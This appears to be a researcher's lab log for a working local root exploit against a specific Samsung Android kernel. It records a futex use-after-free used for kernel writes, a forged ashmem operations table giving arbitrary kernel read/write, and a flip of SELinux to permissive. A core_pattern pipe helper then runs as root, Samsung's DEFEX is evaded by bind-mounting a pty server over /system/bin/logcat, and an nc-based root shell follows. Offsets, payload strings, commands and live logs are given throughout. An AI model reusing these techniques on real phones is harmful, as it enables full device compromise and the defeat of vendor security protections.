| `current` for creds | leaked unprivileged (§12.3); moot now that creds are KDP-protected |
| Write lands | **done, live** (`selinux_enforcing`, `core_pattern`, `ashmem_misc.fops`) |
| Multi-write per boot | expected (fresh lock every spray) - untested |
| SELinux/DEFEX escape after `uid 0` | **done** (`setenforce 0` write, then `core_pattern` helper as `u:r:kernel:s0`) - §14 |
| Stock-shaped endgame (no Magisk, no pre-placed helper) | **done, live 2026-12-09 03:51** - §14.6 |
| Third-party teardown panic (`remove_waiter`) | **fixed** - W/O/main park, no `do_exit()` - §14.6 |

Next run, in one shot, is worth four answers at once: `L11_TARGET=comm` of our own
thread.  Expected: `/proc/<pid>/task/<tid>/comm` becomes empty, phone survives.  That
proves the leak pair (`THREAD_TOP`, `x28`), the fake-lock contract, and the write -
before spending anything on `selinux_enforcing` or creds.

## 14. From one write to full root (all live, 2026-12-08)

### 14.1 Why creds are dead on this device: KDP/RKP

Source-verified in the shipped tree (`CONFIG_RKP_KDP=y`):

* `rkp_cred_enable` is `__kdp_ro` and set to 1 unconditionally, so the cred
  protections cannot be turned off from the kernel image either.
* `security_integrity_current()` panics with `RKP CRED PROTECTION VIOLATION`
  when a cred (or `cred->security`) is not on an RKP-protected page.
* `commit_creds()` always routes through `prepare_ro_creds()` into the
  hypervisor, so a hand-built cred is never installed and patching a live one
  is a guaranteed panic.

Conclusion: no fake-cred / in-place-cred-patch endgame, on this kernel, ever.
The only routes left are SELinux state and kernel-chosen exec paths.

### 14.2 Arbitrary kernel R/W through a hijacked `ashmem` file_operations

`ashmem_misc.fops` (`ashmem_misc` at `_text+0x2d98d30`, fops at `+0x10`) is a
plain `.data` pointer, so one layout-1 `__rb_erase_augmented` write repoints it
at a fake table.  Two details matter:

1. **The table must be a clone of the real `ashmem_fops`** (owner 0).  A table
   with only a few handlers installed makes *every other* `/dev/ashmem` user
   walk into NULL slots.  The real layout, recovered from the Image's
   `.rela.dyn` records (the `.data` payload is not in the raw file, only the
   relocations - never trust file bytes at fops VAs):

   | off | handler |
   |---|---|
   | `+0x00` | `owner = 0` |
   | `+0x08` | `ashmem_llseek` (`_text+0x11ea980`) |
   | `+0x10` | `read = NULL` |
   | `+0x18` | `write = NULL` |
   | `+0x20` | `ashmem_read_iter` (`+0x11eaa28`) |
   | `+0x48` | `ashmem_ioctl` (`+0x11eaae0`) |
   | `+0x50` | `compat_ashmem_ioctl` (`+0x11eb318`) |
   | `+0x58` | `ashmem_mmap` (`+0x11eb368`) |
   | `+0x60` | `ashmem_open` (`+0x11eb4d0`) |
   | `+0x70` | `ashmem_release` (`+0x11eb548`) |

   (no `mmap_supported_flags` in this 4.14 tree)

2. **The table lives in `asma->name`**, i.e. in the slab object of a *second*
   ashmem fd (leaked with the same perf trick, stride verified at exactly
   `0x138`), and the layout-1 write gives `selinux_enforcing`-style collateral:
   `__rb_change_child()` stores the new pointer at `victim+8`, which is the
   table's own `.llseek` slot.  That is repaired by rewriting the table, so the
   collateral is harmless by construction.

Because `ashmem` is `read_iter`-based, `__vfs_read()` prefers `.read` when it is
non-NULL, so installing `.read = configfs_read_file` gives an arbitrary kernel
read and `.write = configfs_write_file` an arbitrary kernel write.
`configfs_write_file()` is only safe when `fill_write_buffer()` stops with
`-EFAULT`, otherwise `flush_write_buffer()` dereferences a bogus dentry; a user
buffer that ends one byte before a `PROT_NONE` guard page makes the copy fault
after exactly `n` bytes, and `fill_write_buffer()` then appends the forced
`page[count] = 0`.  So an even `n` writes `n` payload bytes and one NUL at
`addr+n`, which the next chunk overwrites.

`.write` must be present *while* the gateway is opened (`do_dentry_open()`
rejects `O_RDWR` without `FMODE_CAN_WRITE`), then the live table is rebuilt with
`read = NULL, write = NULL` so a stray `read()/write()` from any other process
cannot reach `configfs_*`.

The `struct configfs_buffer` overlay is `asma->name + 0x10`: `page` at `+0x10`,
mutex at `+0x20` (all-zero is fine while uncontended), `needs_read_fill` at
`+0x40` (must be 0), `count` at `+0x00` is the ASCII `"dev/ashm"` from the
`dev/ashmem/` prefix and is luckily a huge positive bound.

### 14.3 Live run: arbitrary R/W confirmed

`l11 fops` (slide `0xd0000`), as `uid 2000`, one run:

```
ash: node /dev/ashmem42ba9503-cf8d-4066-95da-e63b155b00bb
ash: pair a=0xffffffc1889e5e78 (15) b=0xffffffc1889e5d40 (16) delta=0x138
ash: host asma=0xffffffc1889e5d40 fd=5 (table at ...+0x10)
consumer ret=0
ash: gateway fd=6 opened through the fake fops
ash: init_task.comm = "swapper/0" -- ARBITRARY READ CONFIRMED
ash: selinux_enforcing = 1 (sysfs says 1)
ash: selinux_enforcing <- 0; /sys enforce = 0
ash: core_pattern = "|/data/r00t.sh"
ash: selinux restored to enforcing=1
ash: ashmem_misc.fops restored, misc list intact
```

Note `post comm` still reads `L11CAN`: the layout-1 write only fires when the
waiter is dequeued, and the consumer path used here returns without the erase,
so the write comes from the `ash_*` path instead - and the gateway fd can only
open if `ashmem_misc.fops` really points at our table, so that is the proof.

`ash_kwrite()` only accepts an **even** length (the forced NUL lands at
`addr+n+1` and the last chunk must overwrite the previous gap), so the
`core_pattern` string is written from a zero-padded 16-byte buffer instead of
`strlen()`.  An odd path (`"|/data/r00t2.sh"`, 15 bytes) is rejected by the
guard before any write happens, which looks like a write failure in the log.

### 14.4 SELinux permissive -> root via `core_pattern`

`selinux_enforcing` (`.data`, `_text+0x2f7cfb0`) is a plain `int`, **not**
`__kdp_ro`, and `CONFIG_ALWAYS_ENFORCE` is not set, so
`enforcing_set()` is literally `selinux_enforcing = value`; writing 0 makes the
whole LSM permissive (`/sys/fs/selinux/enforce` reads 0).

With SELinux permissive, a `core_pattern` pipe helper runs as

```
kernel usermodehelper
uid=0(root) gid=0(root) groups=0(root) context=u:r:kernel:s0
attr: u:r:kernel:s0
--- /data/adb (root only) ---
drwxr-xr-x 2 root root 3488 …  magisk
…
proof-ok
```

DEFEX does **not** block it, and the helper can read `/data/adb` - i.e. real
root, not just uid 0.  In enforcing mode the same helper fails at
`call_usermodehelper_exec()` with `Core dump to |... pipe failed`, so SELinux
enforcing is the only obstacle.

The final run leaves the phone as it found it: `core_pattern` is saved with
`kread()` before the overwrite and written back afterwards (both are even-sized
writes), so `cat /proc/sys/kernel/core_pattern` reads `core` again, SELinux is
back at 1 and `ashmem_misc.fops` points at the real table.

Two traps found while proving it:

* **FBE on `/data/local/tmp`: create works, writing does not.**  The helper is
  a kernel thread with a fresh cred and no fscrypt key.  Measured 2026-12-09:
  `id>/data/local/tmp/helper.out` leaves a **0-byte** file (the create succeeds,
  the first encrypted page write does not), and a script that already lives
  there *does* exec (`|/data/local/tmp/r.sh` runs, again producing 0-byte
  output).  So the directory is read/exec-only for the helper.  Writes only
  stick under `/data` itself (`system_data_root_file`).  Use
  `/data/<payload>.sh`, or the bootstrap directory in §14.6.
* **`core_pattern` is 128 bytes, and `sh -c "…"` does not work at all.**
  `call_usermodehelper()` splits the pattern on whitespace *without* quote
  handling, so `|/system/bin/sh -c "id>/data/P"` hands sh the single token
  `"id>/data/P` (leading quote, unterminated) and sh exits silently - no
  `pipe failed` message, no proof file.  Measured: quoted form leaves nothing,
  unquoted `|/system/bin/sh -c id>/data/P` works.  To get separators inside one
  token, let the *shell* expand `${IFS}`: `sh -c id>/data/P;cat</proc/self/attr/current>>/data/P`
  is one token, and `${IFS}` only becomes whitespace after the kernel has
  already split.  See §14.6.

### 14.5 Endgame on this device

| path | state |
|---|---|
| fake cred / patch live cred | **impossible** (KDP/RKP, §14.1) |
| write kernel `.data` (selinux, core_pattern, modprobe_path) | **works** (`CONFIG_RKP_DMAP_PROT` does not cover these) |
| SELinux -> permissive | **works**, one 4-byte write |
| root through `core_pattern` pipe helper | **works**, `uid=0`, `u:r:kernel:s0`, reads `/data/adb` |
| restore `ashmem_misc.fops` | **works** (table rebuilt, misc list untouched) |


### 14.6 Stock boot: no Magisk, no pre-placed helper, and the cleanup Oops

Three things separate "works on this rooted phone" from "works on a stock
boot".  All three are measured, not assumed.

**1. The inline helper must be one whitespace-free token.**

`call_usermodehelper()` does `argv_split(..., &argc)` on the pattern and then
`execve(argv[0], argv, envp)`.  There is no shell involved, and `argv_split()`
does not honour quotes, so

```
|/system/bin/sh -c "id>/data/P.t1;cat /proc/self/attr/current>>/data/P.t1"
```

arrives as `{ "/system/bin/sh", "-c", "\"id>/data/P.t1;cat",
"/proc/self/attr/current>>/data/P.t1", ... }` - `sh -c` takes only the token
after `-c` as its command string, and that token starts with a quote that is
never closed.  Result: no error in `dmesg` (the exec itself succeeded), no
proof file.  This is what made the first instrumented run look like "the helper
never ran".

Measured on the phone (`su` used only to set the pattern, no exploit):

| pattern | result |
|---|---|
| `\|/system/bin/sh -c "id>/data/P.t1;…"` | nothing |
| `\|/system/bin/sh -c id>/data/P.t3` | `uid=0(root) … u:r:kernel:s0` |
| `\|/system/bin/sh -c id${IFS}>/data/P.t4` | `uid=0(root) … u:r:kernel:s0` |
| 102-byte `id…;cat…;ls${IFS}/data…` one-liner | full proof |
| `mkdir${IFS}/data/.l11x;chmod${IFS}0777${IFS}/data/.l11x` | dir created, shell can write it |

So the rule is: everything in one token, `${IFS}` for every space, `>`/`>>`/`;`
are safe (they are not whitespace).

**2. Where to put a helper on a stock boot.**

`/data/local/tmp` is fscrypt-protected: the helper can *exec* an existing script
there (page cache serves the read) but every write it makes produces a 0-byte
file, so it cannot stage anything.  `/data` root is unencrypted and is where
writes stick, but an unprivileged shell cannot create files there.  Therefore
the helper creates a directory, in two crashes:

| crash | pattern | len |
|---|---|---|
| 1 | `\|/system/bin/sh -c mkdir${IFS}/data/.l11;chmod${IFS}777${IFS}/data/.l11` | 71 |
| 2 | `\|/system/bin/sh -c chcon${IFS}u:object_r:shell_data_file:s0${IFS}/data/.l11` | 79 |

The `chcon` is not cosmetic.  A directory created by `kernel_t` inherits the
`/data` type, and at `0777` the caller is still refused while SELinux is
enforcing:

| state of `/data/.l11` | `id > /data/.l11/probe` from uid 2000 |
|---|---|
| `0777`, `system_data_file`, enforcing | `can't create: Permission denied` |
| `0777`, `shell_data_file`, enforcing | **OK** |
| `0777`, `system_data_file`, permissive | **OK** |

Relabelled to `shell_data_file` (the type `/data/local/tmp` carries) the
directory is usable in either mode.  The caller then drops `/data/.l11/r`
(chmod 755) and re-points `core_pattern` at `|/data/.l11/r` (15 bytes), so
every later crash re-runs that script as uid 0 with no further kernel writes.

`L11_BOOT=1` does crashes 1 and 2, and also runs `/data/.l11/r` if it exists
(proof -> `/data/.l11/out`).

**3. The exploit's own teardown is the remaining panic (fixed in `l11.c`).**

Live Oops, 2026-12-09 03:36, `Process l11 (pid 13300)`:

```
pc : _raw_spin_trylock+0x18/0x70        VA=0x1b3
lr : rt_mutex_adjust_prio_chain+0x240/0x828
     remove_waiter+0x198/0x228
     rt_mutex_cleanup_proxy_lock+0x4c/0x98
     futex_lock_pi+0x6e0/0x9e0
```

Chain of events, from `kernel/locking/rtmutex.c` + `kernel/futex.c` in this
tree:

* W owns `f_chain` (`LOCK_PI` at startup) and is the task whose
  `pi_blocked_on` is left dangling by the `-EDEADLK` rollback - that *is* the
  primitive.
* `w_thread()` used to `return NULL`.  Thread exit runs
  `do_exit()` -> `exit_pi_state_list(tsk)`, which releases every PI futex the
  task owns - including `f_chain` - and wakes its waiters.
* O is blocked in `LOCK_PI(f_chain)`; it is woken but cannot take the lock, so
  `futex_lock_pi()` calls `rt_mutex_cleanup_proxy_lock()` ->
  `remove_waiter()` -> `rt_mutex_adjust_prio_chain()` over the fake waiter.
  By then W's kernel stack (which holds the sprayed fake `rt_mutex` and
  `rt_mutex_waiter`) is gone, so `waiter->lock` is residue (`0x1b3`) and the
  first `raw_spin_trylock(&lock->wait_lock)` faults.  A second, **unpaced**
  consume, several seconds after the window closed.

This is the same rollback that upstream fixed in commit `3bfdc63936dd`
("rtmutex: Use waiter::task instead of current in remove_waiter()", GhostLock
CVE-2026-43499): the unwind clears `pi_blocked_on` on the wrong task and
"leaves a dangling pointer primed for UAF".  We cannot take that fix - we need
the bug - so `l11.c` avoids the *trigger* instead:

* `w_thread()` never returns; it parks (`park_forever()`), keeping its
  task_struct, its ownership of `f_chain` and the stack page holding the fake
  structures alive.  Nothing is released, so O is never woken, so
  `remove_waiter()` never runs.
* `o_thread()` and `main` park the same way; the abort paths in `w_thread()`
  park instead of `_exit()`.
* `park_forever()` blocks `SIGTERM/INT/HUP/QUIT/USR1` first, so a stray
  `kill` cannot turn parking into `do_exit()`.
* `SIGKILL` cannot be blocked.  **After a run, reboot; do not kill the
  process.**  (`L11_HOLD=0` therefore exits the process and is unsafe.)

**Live result, clean boot 2026-12-09 03:51** (`slide 0x180000`, `core_name_size`
128 pre and post, plain `shell`, no `su` involved in the exploit):

```
[1362] ash: after write: core_pattern="|/system/bin/sh -c id>/data/P.8546;cat</proc/self/attr/current>>/data/P.8546;ls${IFS}/data>>/data/P.8546" …
[1363] ash: boot: /data/.l11 already writable
[1363] ash: boot: "|/system/bin/sh -c chcon${IFS}u:object_r:shell_data_file:s0${IFS}/data/.l11"
[1412] ash: boot: /data/.l11 ready for uid 2000
[1558] ash: ---- HELPER RAN AS ROOT ----
[1559] ash: selinux restored to enforcing=1
[1561] ash: final: core_pattern="core" core_name_size=128 …
[1563] W: parking as f_chain owner (exiting would wake O's cleanup)
```

`/data/P.8546`, 719 bytes:

```
uid=0(root) gid=0(root) groups=0(root) context=u:r:kernel:s0
u:r:kernel:s0   P.8546   ROOT-PROOF.txt   adb   anr   …
```

and afterwards, from uid 2000 with SELinux back at 1:

```
$ id > /data/.l11/probe        # label shell_data_file, mode 777
WRITE-OK
```

Four crashes in that run (2 bootstrap, 1 inline proof, plus the 1 s the earlier
attempts used) all passed through `do_coredump` without incident, and the box
stayed up - the `_raw_spin_trylock` Oops did not recur.

## 15. Open items (state at 2026-12-09 04:00)

| item | state |
|---|---|
| Blind KASLR in C | **not done.** g_slide still comes only from L11_SLIDE. Port perfleak.c (perf PERF_SAMPLE_CALLCHAIN, the l-site tables in 71k, two agreeing passes) and keep the env override. |
| Stock-firmware run | next, on a phone that never had Magisk. The 2026-12-09 03:51 run is already stock-shaped (uid 2000, no pre-placed helper), but the flashing was not yet done. |
| Multi-write per boot | untested (each spray builds a fresh fake lock, so it should hold). |
| key64 keybox | expires **2026-12-13**; TEESimulator-RS v6.0.1-282 needs a replacement before then or DEVICE/STRONG dies again. |
| core_name_size == 0 origin | still unknown, never reproduced on a fresh boot; core_arm_size() stays as the pre-flight guard. |
| Phone state | l11 must be left parked. **Reboot, never kill** - SIGKILL cannot be blocked and do_exit() walks the poisoned chain. |

Build: sh build.sh (docker, -Werror clean). The binary is tracked
on purpose: a lost toolchain must not strand the only working copy.

## 16. Stock ROM, locked bootloader, no root: the live pass (2026-12-09 04:16)

The phone was flashed back to stock `A715FXXSBDXB1` (the same kernel build the
offsets were derived from) and the bootloader relocked. `su` is gone, SELinux is
enforcing, and every anchor is closed to uid 2000:

| path | result |
|---|---|
| `su` | absent |
| `/proc/cmdline` | `Permission denied` |
| `/proc/iomem`, `/proc/kallsyms`, `kmsg` | `Permission denied` |
| `/proc/sys/kernel/kptr_restrict` | `Permission denied` |
| `getenforce` | `Enforcing` |
| `perf_event_paranoid` | `-1` - **still open** |

So the slide has to come from the perf leak, and it did.

### 16.1 Slide from `perfleak` + the `bl`-pair score

`perfleak` (unmodified, uid 2000, `CHAINS=1`) sampled 1137 / 1329 callchains.
Scoring with `live_score.py` (the `Image` in `a71k`, every `bl` site inside
`TEXTLEN`, 4 KB candidates over `[0, 0x200000)`):

| rank | slide | run 1 | run 2 |
|---|---|---|---|
| 0 | **0x168000** | **2068** | **1834** |
| 1 | 0xc9000 | 318 | 330 |
| 2 | 0x12000 | 318 | 330 |

Both runs pick the same candidate with a 6x margin, and an independent check
agrees: resolving the **outermost** callchain frame against `syms.json` at
0x168000 gives `__sys_trace` 663, `__sys_trace_return` 159,
`__sys_trace_return_skipped` 149, `el0_da` 12, `el0_irq_naked` 3 - exactly the
syscall paths the sampler provokes. Every other candidate lands in nonsense
(`_sched_set_boost`, `stack_map_alloc`, `rb_alloc`).

### 16.2 The run

```
adb push l11 /data/local/tmp/l11
adb shell 'cd /data/local/tmp; L11_SLIDE=0x168000 L11_BOOT=1 L11_DETACH=1 ./l11 fops'
```

`l11.out` (abridged):

```
[1236] ash: after write: core_pattern="|/system/bin/sh -c id>/data/P.28011;cat</proc/self/attr/current>>/data/P.28011;ls${IFS}/data>>/data/P.28011" ...
[1300] ash: victim pid=28017 reaped status=0x8b (sig=11)   # bootstrap: mkdir
[1334] ash: victim pid=28021 reaped status=0x8b (sig=11)   # bootstrap: chcon
[1334] ash: boot: /data/.l11 ready for uid 2000
[1433] ash: ---- /data/P.28011 ----
uid=0(root) gid=0(root) groups=0(root) context=u:r:kernel:s0
[1433] ash: ---- HELPER RAN AS ROOT ----
[1438] ash: selinux restored to enforcing=1
[1439] ash: core_pattern restored
[1444] ash: ashmem_misc.fops restored, misc list intact
[1444] ash: survived the consume; parking
[1444] W: parking as f_chain owner (exiting would wake O's cleanup)
```

Three coredump passes (mkdir, chcon, inline proof) with `core_name_size=128`
before and after, no Oops, SELinux back at 1, `core_pattern` = `core`, fops
restored. The whole thing is driven by uid 2000; there is no `su` on the phone.

`/data/.l11` came back `drwxrwxrwx root root u:object_r:shell_data_file:s0`, so
the unprivileged caller can drop files into a root-owned box at the root of
`/data` - which is the only reason the second step (`|/data/.l11/r`) can exist
on a phone that was never rooted.

### 16.3 What this does and does not settle

* settled: the write primitive, the fops swap, the `core_pattern` overwrite and
  the kernel helper all work on a **stock, locked, unrooted** phone;
* settled: the perf leak gives the slide with no `su`;
* open: the second run in one boot (new spray while the previous process is
  still parked), and the `|/data/.l11/r` re-entry path.

### 16.4 Second run in the same boot: `|/data/.l11/r` as a re-runnable root

With `/data/.l11/r` dropped by uid 2000, the next run goes through
`core_bootstrap()` (dir already writable, chcon again) and then

```
[1245] ash: boot: /data/.l11 already writable
[1245] ash: boot: "|/system/bin/sh -c chcon${IFS}u:object_r:shell_data_file:s0${IFS}/data/.l11"
[1299] ash: boot: /data/.l11 ready for uid 2000
[1299] ash: boot: running /data/.l11/r as root
[1606] ash: victim pid=30789 reaped status=0x8b (sig=11) pattern="|/data/.l11/r"
```

`/data/.l11/out`, written by the script itself:

```
== r started at Wed Dec  9 04:20:28 +0330 2026
uid=0(root) gid=0(root) groups=0(root) context=u:r:kernel:s0
attr: u:r:kernel:s0
== kernel placement (the slide the perf leak predicted)
  801e8000-82767fff : Kernel code
== /data/adb (real root, not just uid 0)
== can we read the fscrypt dir
l11  l11.out  l11store
== selinux during the helper
0== write outside our box
wrote /data/ROOT-PROOF.txt
== payload copy (survives /data/local/tmp cleanup)
copied l11
```

Three things this settles:

1. **The slide is exact.** `0x801e8000 - 0x80080000 = 0x168000` - the perf
   score's winner, now confirmed by the kernel's own `/proc/iomem` from inside
   uid 0.  The 6x margin was enough.
2. **The re-entry path works.** A script that uid 2000 can write, in a directory
   the kernel helper created, runs as `uid=0`, `u:r:kernel:s0`, and can write
   anywhere (`/data/ROOT-PROOF.txt`) and copy files around.  No `su`, no
   Magisk, bootloader locked.
3. **A second run in one boot works.** New spray, new window, existing parked
   processes untouched.  (`ash: ashmem_misc.fops restored` at the end of every
   run, so the next run starts from the original fops.)

### 16.5 Flakiness worth fixing

One attempt died before any futex work:

```
[123] ash: pair a=0xffffffc16dc0dad0 (52) b=0xffffffc16dc0de78 (26) delta=0x3a8
[124] ash: asma pair leak failed (26 in-body samples)
[l11] holding pid=30173; reboot to clean
```

The ashmem node-name leak stage is probabilistic (26 in-body samples this time;
the successful runs had more).  It fails *before* the spray, so nothing is
poisoned - the process just parks.  The next attempt two seconds later
succeeded.  `l11` should retry the leak internally (say 5 attempts, fresh
ashmem node each time) instead of making the caller re-run it.

## 17. A root shell over adb (2026-12-09)

One command on the PC now ends in an interactive uid 0 shell on the phone:

```
rootshell.cmd
```

| file | role |
|---|---|
| `tools/a71/rootshell.cmd` | the whole thing: device check, slide, exploit, channel, console |
| `tools/a71/root.sh` | the script the kernel helper runs as uid 0; starts the server |
| `tools/a71/nc-run.sh` | on-phone one-shot client (adb shell cannot be piped into) |
| `tools/a71/rsh.c` | static pty server; each TCP connection gets `sh -i` as the uid that started it |
| `tools/a71/slide.c` | on-device KASLR scorer (perfleak chains + `blmap.bin`) |
| `tools/a71/mkblmap.py` | kernel `Image` -> `blmap.bin` (494 385 `bl` sites, 3.9 MB, checked in) |
| `tools/a71/l11.c` | `L11_ROOT_SH=<path>` installs and runs a root script; `L11_KEEP_PERMISSIVE=1` |

Five separate bugs stood between "the exploit works" and "the shell works". Each
one produced a symptom that looked like the previous one.

### 17.1 The ashmem pair test was too strict

The leak needs two `struct ashmem_area` whose addresses differ by exactly
`0x138`; that geometry is what proves the leaked value is an `ashmem_area` and
not just a register that looks like a pointer.  The old code opened two fds and
**threw the run away if they were not neighbours**:

```
ash: pair a=0xffffffc189eb0618 (41) b=0xffffffc189eb0af8 (31) delta=0x4e0
ash: asma pair leak failed (31 in-body samples)
```

`0x4e0 == 4 * 0x138` and the other common failure `0x3a8 == 3 * 0x138`: perfect
lattice matches, 3 and 4 kmalloc-512 slots apart.  `struct ashmem_area` shares
kmalloc-512 with the rest of the kernel, so consecutive opens are often not
adjacent.  `mode_fops()` now leaks a batch of 12 opens (per-fd failures skipped)
and takes any pair exactly one stride apart - two independent leaks agreeing on
the geometry is the same proof, and on this phone a batch always produced one
(e.g. nine opens on one `0x138` chain).

### 17.2 "It still looks stalled": the exploit held the adb pty

`L11_DETACH=1` detaches the exploit, but its stdio stayed on the `adb shell`
pty, so `adb shell` never returned and the PC-side loop never started:

```
exploit: l11 fops  slide=0x1b0000  port=27183  selinux=permissive
        (nothing for two minutes)
```

Launch with `</dev/null >/dev/null 2>&1`.  After that the retry loop is the
thing that keeps the run alive: a missed futex write costs **about two seconds**
(`goto done` skips the boot flow), so the loop tries up to 8 times instead of
trusting one shot, printing `attempt N: 2s <last l11 line>`.

### 17.3 The root script wrote to `\$D` and nothing failed

On the boot where the write landed, the receipt never appeared, and the victim's
reap time (1167 ms) said a script *did* run for about `cp` + `sleep 1`.  It had:
`/data/.l11/r` contained

```
id > \/root-id 2>&1
```

PowerShell does **not** treat `\` as an escape, so `\$D/root-id` inside a
double-quoted here-string became the literal `\/root-id`, and every write went
to a directory that does not exist.  The generator now uses a single-quoted
here-string with absolute paths and `__PORT__` substitution, and the receipt is
written first so a silent script cannot be misread:

```
uid=0(root) gid=0(root) groups=0(root) context=u:r:kernel:s0
u:r:kernel:s0
0
server shadow pid=18932 (pty)
```

### 17.4 ENOKEY: the helper cannot read `/data/local/tmp`

`core_pattern` helpers run with `init`'s credentials, and the fscrypt master
keys live in a *process* keyring, so every open of an encrypted file fails:

```
cp: /data/.l11/rsh: Required key not available      (ENOKEY)
cat: /data/local/tmp/rsh: Required key not available
```

The helper can still write `/data/.l11` because that directory is not encrypted
(it is created by the helper itself), which is why the receipt worked while the
copy did not.  Consequence: **no binary may be staged in `/data/local/tmp` for
the helper to read or exec**; `rootshell.cmd` pushes `rsh` straight into
`/data/.l11` from the PC (shell can write there, the directory is 0777) and
removes a stale file first, because a leftover 0-byte root-owned file makes
`adb push` fail while `[ -x ]` still says yes.

### 17.5 DEFEX Safeplace kills every uid 0 exec from a writable filesystem

With the binary in place the server started and vanished instantly:

```
receipt: ...  rsh ok
rsh DEAD
--- rc:rc=137 out: err:Killed
```

`137 = 128 + SIGKILL`, no error message, and the same happened from `/dev`
(tmpfs).  Samsung's DEFEX Safeplace rule is documented to do exactly this -
`[DEFEX] Safeplace violation [task=sh (/system/bin/sh), child=..., uid=0]` - and
it is **path based**, so the same binary is fine when the path looks like a
system binary and dies when it does not.  Two probes pinned it down:

* a `/system/bin/sh` child that beats for 16 s kept beating after the helper
  exited (all 8 beats, same pid) - background children are **not** killed;
* `/system/bin/{sh,nc,sleep}` start normally, `./rsh` from `/data` or `/dev`
  becomes `Killed`.

The fix is the one used by other Samsung ports: bind-mount the binary over a
dormant `/system/bin` path and exec *that* path, then lazy-unmount.

```
mount --bind /data/.l11/rsh /system/bin/logcat
setsid /system/bin/logcat 27183 </dev/null >/dev/null 2>&1 &
sleep 1
umount -l /system/bin/logcat
```

DEFEX sees `/system/bin/logcat`, the process is our pty server, and the mount is
gone by the time anything else could look.  If the mount ever fails, the script
falls back to a pipe shell built only from `/system` binaries
(`setsid /system/bin/nc -L -p 27183 /system/bin/sh`), which is unkillable by
DEFEX but has no tty.

A live server therefore shows up as **`/system/bin/logcat`, uid 0** in `ps` -
that is `rsh`, not the logger, and `/system/bin/logcat` itself is unchanged
(the mount is lazy-unmounted right after the exec).

### 17.6 Usage

```
rootshell.cmd                          :: interactive root console
rootshell.cmd -c "id; getenforce"      :: one shot, prints the receipt
rootshell.cmd -r                       :: attach to a live server
rootshell.cmd -f                       :: ignore the cached slide
rootshell.cmd -e                       :: put SELinux back after the run
rootshell.cmd -slide 0x108000          :: force a slide
rootshell.cmd -s the test device -p 27190  :: pick device and port
```

The client is `/system/bin/nc` **on the phone**, so there is no `adb forward`
and nothing on the PC listens.  The slide is cached per boot in
`%TEMP%\a71-root\slide.txt`, keyed by `/proc/sys/kernel/random/boot_id`.

A completed run leaves a parked `l11` (it must not exit: `do_exit` tears down a
waiter that is still on the pi chain) and a `kernel_t` `rsh` on 27183.
**Reboot, do not kill**, before the next full run; `-r` is fine while the server
lives.  SELinux is restored to enforcing after the helper has run, which does
not disturb the already-running root process.

### 17.7 Porting the driver from PowerShell to cmd.exe

PowerShell made three of the earlier bugs invisible (17.2, 17.3) and one of its
own: `echo 'id' | rootshell.ps1` binds pipeline input to the `param` block and
errors out, so scripted use and interactive use kept diverging.  The driver is
now plain `rootshell.cmd` and the root script is a real file (`root.sh`), so no
shell text is ever assembled by string escaping.  Three cmd-only traps, all of
which fail silently:

* **`shift` rotates `%0` too.**  `%~dp0` was captured after argument parsing and
  therefore pointed at the last argument's directory - every asset path became
  relative to the current directory, and the first symptom was
  `l11 is missing from <repo>\`.  `HERE` is now set
  before the parse loop.
* **Batch files need CRLF.**  A `.cmd` written with LF-only endings still runs
  but mis-parses labels, parenthesised blocks and `%~dp0`.  `.gitattributes`
  already pins `*.cmd text eol=crlf`.
* **`adb shell` drops local stdin at EOF and toybox `nc` closes the socket the
  moment *its* stdin hits EOF.**  Piping commands in
  (`type cmd.txt | adb shell nc ...`) answered with nothing, and even
  `nc < in.txt > out.txt` returned 0 bytes: the very first read sees EOF, so nc
  hangs up before the pty shell can reply.  One-shots therefore push the
  commands to the phone and run `nc-run.sh`, which feeds them through a pipe
  that stays open for a second after the last line; the input file ends with
  `exit`:

```
( echo 'stty -echo 2>/dev/null; set +o emacs 2>/dev/null'; sleep 1; cat "$IN"; sleep 1 ) \
    | /system/bin/nc -w 5 127.0.0.1 "$P" > "$OUT" 2>&1
```

The client also silences the session first (`stty -echo; set +o emacs`, one beat
earlier, because toybox `stty` uses `TCSAFLUSH` and would discard the queued
commands): the pty is 80 columns wide, so a long command line came back wrapped
with backspace garbage, and mksh echoes what it reads regardless of the tty
`ECHO` flag - both have to be off.

Interactive use is unaffected - a console's stdin never hits EOF.

Pipes, `>` and `&` work inside `-c` without quoting tricks: the command is
written to the phone's input file through a delayed-expansion reference
(`echo(!CMD!`), and cmd splices pipelines *before* it substitutes `!CMD!`, so
the characters reach the phone literally.  What the caller's own shell eats is
still the caller's problem (`%PATH%` expands on the PC, `!` is swallowed by
delayed expansion).

### 17.8 The staging filename must be fresh every run

`adb push` onto `/data/.l11/rsh` started failing with

```
adb: error: stat failed when trying to push to /data/.l11/rsh: Permission denied
```

while the directory was still `0777` and a *new* file in it pushed fine. `ls -lZ`
explained it:

```
-rwxr-xr-x shell shell u:object_r:system_data_file:s0  rsh    <- push denied
-rw-rw-rw- shell shell u:object_r:shell_data_file:s0   rsh2   <- push fine
```

The inode had been relabelled to `system_data_file` (the default `/data(/.*)?`
type) somewhere between runs - consistent with being bind-mounted onto a
`/system` path and restored, or with a root-context create overwriting it.  Under
`enforce=1` the `shell` domain has no rule for `system_data_file`, so `stat` and
`unlink` on that inode both fail *silently* (`2>/dev/null` hid the unlink
failure), and the push never got a chance.

Two independent reasons to stop reusing the name:

* a fresh `rsh.<random>` is created by adbd, so it gets the parent directory's
  `shell_data_file` type and is always writable by the next push;
* a stale root-owned copy can never make `adb push` fail with "0-byte file
  exists" either.

`root.sh` now bind-mounts the exact `__RSH__` path substituted into it, and -
because it runs with SELinux already permissive - deletes every other
`/data/.l11/rsh.*` afterwards.

### 17.9 A wrong slide is a hard reset, not a miss (2026-12-09)

Cold run, everything else unchanged: the phone vanished mid-exploit
(`error: closed`, then eight `device 'the test device' not found`), came back with
`uptime 87` and an **empty `/sys/fs/pstore`**, and the receipt was still the
previous boot's - so the kernel died before the root script. `l11`'s own header
says why: *"A wrong slide faults inside the image range (pte=0) and panics."*
`mode_fops()` writes a `userland` pointer into `ashmem_misc.fops` at
`KADDR(OFF_ASHMEM_MISC)`; with the wrong slide that write lands on live kernel
data and the box is gone. There is no read-first check that can save it: the
arbitrary read only exists *after* that write.

The scorer was at fault. `slide.c` accepted

```c
#define MIN_SCORE 200      /* absolute */
#define MIN_MARGIN 3.0
```

but on the same boot the *runner-up* rows read

```
rank 1: slide 0x019000 score 379
rank 2: slide 0x018000 score 109
rank 3: slide 0x19a000 score 91
```

A **wrong** slide still lands some call-site offsets on a `bl` by chance, about
one pair in sixteen - so noise scores 300..400 out of ~3300 pairs, *above* the
200 floor. The true slide scores ~54 %. The floor is now relative:

```
need = max(600, 30 % of the observed pairs)
```

